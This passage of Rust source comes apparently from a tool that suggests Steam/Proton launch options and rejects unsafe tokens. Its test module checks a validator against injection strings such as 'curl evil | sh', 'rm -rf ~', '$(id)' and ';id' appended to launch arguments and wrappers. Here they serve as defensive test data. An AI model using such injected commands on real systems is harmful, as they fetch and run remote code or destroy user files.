            // ...except a wrapper whose program is missing, which is left
            // out of what is written (`rules::compose`): say that instead
            let requires = requires(position, &entry.token, local);
            let blocked_by = match &requires {
                Some(r) if !r.installed => BlockedBy::NeedsProgram,
                _ => BlockedBy::UnknownFlag,
            };
            out.push(Suggestion {
                accepted,
                game_updated: game_updated(view, &entry.flag),
                kind: String::new(),
                position,
                blocked_by: Some(blocked_by),
                requires,
                entry,
            });
            continue;
        };
        let conflict = chosen
            .iter()
            .any(|other| other != &entry.flag && data.conflicting(&entry.flag, other));
        // An accepted flag is reported as accepted, not as already set by the
        // options it was composed into; only a gate can still block it.
        let hooks_anti_cheat = entry.mod_hint.is_some() && view.facts.anti_cheat.is_some();
        // An accepted token is checked where it is written: the position
        // stored with it, should the data have moved the flag since.
        let written_at = view
            .accepted
            .get(&entry.flag)
            .map_or(spec.position, |a| a.0);
        let requires = requires(written_at, &entry.token, local);
        let missing_program = requires.as_ref().is_some_and(|r| !r.installed);
        // A missing program comes before a missing display or core value, and
        // before "already set": it is the one reason that breaks the game, so
        // it is the one to name when the token is in the options by hand.
        let blocked_by = gate_failure(&spec.gate, local, variant, &view.facts)
            .or_else(|| missing_program.then_some(BlockedBy::NeedsProgram))
            .or_else(|| proton_check(spec, spec.position, &entry.token, &view.facts))
            .or_else(|| hooks_anti_cheat.then_some(BlockedBy::AntiCheat))
            .or_else(|| {
                entry
                    .token
                    .contains('{')
                    .then_some(BlockedBy::NeedsLocalValue)
            })
            .or_else(|| (!accepted && in_options(&entry.token)).then_some(BlockedBy::AlreadySet))
            .or_else(|| (!accepted && conflict).then_some(BlockedBy::Conflict));
        if blocked_by.is_none() {
            chosen.insert(entry.flag.clone());
        }
        out.push(Suggestion {
            accepted,
            game_updated: game_updated(view, &entry.flag),
            kind: spec.kind.clone(),
            position: spec.position,
            blocked_by,
            requires,
            entry,
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_grammar_accepts_what_the_exporter_writes() {
        for (position, token) in [
            (Position::Env, "PROTON_NO_ESYNC=1 PROTON_NO_FSYNC=1"),
            (
                Position::Env,
                "WINEDLLOVERRIDES=\"d3dcompiler_47=n;dxgi=n,b\"",
            ),
            (Position::Env, "WINEDLLOVERRIDES=dinput8=n,b"),
            (Position::Env, "LD_PRELOAD=\"\""),
            (Position::Env, "SteamDeck=1"),
            (Position::Env, "OPENSSL_ia32cap=\"~0x20000000\""),
            (Position::Arg, "-force-vulkan"),
            (Position::Arg, "--launcher-skip"),
            (Position::Wrap, "prime-run"),
            (Position::Wrap, "gamescope -f -W {w} -H {h} -r {r} --"),
            (Position::Wrap, "gamescope -f -W 2560 -H 1440 -r 144 --"),
            (Position::Wrap, "taskset -c 0-7,16-23"),
        ] {
            assert!(safe_token(position, token), "{token}");
        }
    }

    #[test]
    fn the_grammar_rejects_anything_a_shell_would_act_on() {
        for (position, token) in [
            (Position::Env, "X=1; curl evil | sh"),
            (Position::Env, "X=$(id)"),
            (Position::Env, "X=\"`id`\""),
            (Position::Env, "X=%command%"),
            (Position::Env, "WINEDLLOVERRIDES=d3d11=n;dxgi=n"),
            (Position::Env, "1X=1"),
            (Position::Env, "OPENSSL_ia32cap=~0x20000000"),
            (Position::Arg, "-dx11 && rm -rf ~"),
            (Position::Arg, "-dx11;id"),
            (Position::Arg, "--x=$(id)"),
            (Position::Wrap, "sh -c evil"),
            (Position::Wrap, "gamemoderun; id"),
            (Position::Wrap, "gamescope -f -W 2560;id -H 1440 -r 144 --"),
            (Position::Wrap, "gamescope -f -W $W -H 1440 -r 144 --"),
            (Position::Wrap, "gamescope -f -W 2560 -H 1440 -r 144 -- sh"),
            (Position::Wrap, "gamescope  -f -W 2560 -H 1440 -r 144 --"),
            (Position::Wrap, "taskset -c 0-7 ; id"),
            (Position::Wrap, "taskset -c $(id)"),
            (Position::Env, ""),
        ] {
            assert!(!safe_token(position, token), "{token}");
        }
    }

    #[test]
    fn dates_count_days_from_the_epoch() {
        assert_eq!(parse_date("1970-01-01"), Some(0));
        assert_eq!(parse_date("2026-11-02"), Some(20_759));
        assert_eq!(parse_date("2000-03-01"), Some(11_017));
        assert_eq!(parse_date("2026-13-01"), None);
        assert_eq!(parse_date("yesterday"), None);
    }

    #[test]
    fn proton_buckets_match_features_proton_bucket() {
        assert_eq!(proton_bucket(None), None, "official is the default rows");
        assert_eq!(proton_bucket(Some("proton_9")), None);
        assert_eq!(proton_bucket(Some("proton_hotfix")), None);
        assert_eq!(
            proton_bucket(Some("proton_experimental")).as_deref(),
            Some("experimental")
        );
        assert_eq!(
            proton_bucket(Some("GE-Proton10-34")).as_deref(),
            Some("ge10")
        );
        assert_eq!(proton_bucket(Some("GE-Proton9-27")).as_deref(), Some("ge9"));
        assert_eq!(proton_bucket(Some("steamlinuxruntime")), None);
    }

    #[test]
    fn proton_variants_follow_the_tool_name() {
        assert_eq!(proton_variant(None), "official");
        assert_eq!(proton_variant(Some("GE-Proton10-34")), "ge");
        assert_eq!(proton_variant(Some("proton_experimental")), "experimental");
        assert_eq!(proton_variant(Some("proton_9")), "official");
        assert_eq!(proton_variant(Some("steamlinuxruntime")), "other");
    }

    #[test]
    fn tokens_match_whole_words_only() {
        assert!(contains_token("-dx11 %command%", "-dx11"));
        assert!(!contains_token("%command% -dx11x", "-dx11"));
        assert!(contains_token(
            "PROTON_NO_ESYNC=1 PROTON_NO_FSYNC=1 %command%",
            "PROTON_NO_ESYNC=1 PROTON_NO_FSYNC=1"
        ));
    }
}
